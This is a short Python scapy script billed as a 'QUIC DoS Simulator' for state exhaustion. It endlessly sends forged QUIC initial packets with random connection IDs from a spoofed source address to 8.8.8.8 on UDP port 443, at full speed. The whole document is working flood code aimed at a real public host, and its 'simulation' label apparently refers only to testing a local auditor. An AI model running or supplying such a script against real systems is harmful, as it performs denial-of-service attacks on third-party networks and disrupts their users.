from scapy.all import Ether, IP, UDP, sendp, Raw
import random
import os

print("--- QUIC DoS Simulator (State Exhaustion) ---")
INTERFACE = "Wi-Fi" # Ensure this matches your auditor

def generate_random_cid(length=8):
    return os.urandom(length)

def launch_dos():
    print(f"[*] Bombarding {INTERFACE} with unique QUIC Connection IDs...")
    try:
        while True:
            # Create a unique CID for every packet
            fake_cid = generate_random_cid()
            payload = b'\xc0\x00\x00\x00\x01' + bytes([len(fake_cid)]) + fake_cid + b'\x00'
            
            # Craft Layer 2 Packet
            pkt = Ether() / IP(src="10.99.99.99", dst="8.8.8.8") / UDP(sport=5000, dport=443) / Raw(load=payload)
            
            # Send as fast as possible
            sendp(pkt, iface=INTERFACE, verbose=False)
            
    except KeyboardInterrupt:
        print("\n[*] DoS Simulation stopped.")

if __name__ == "__main__":
    launch_dos()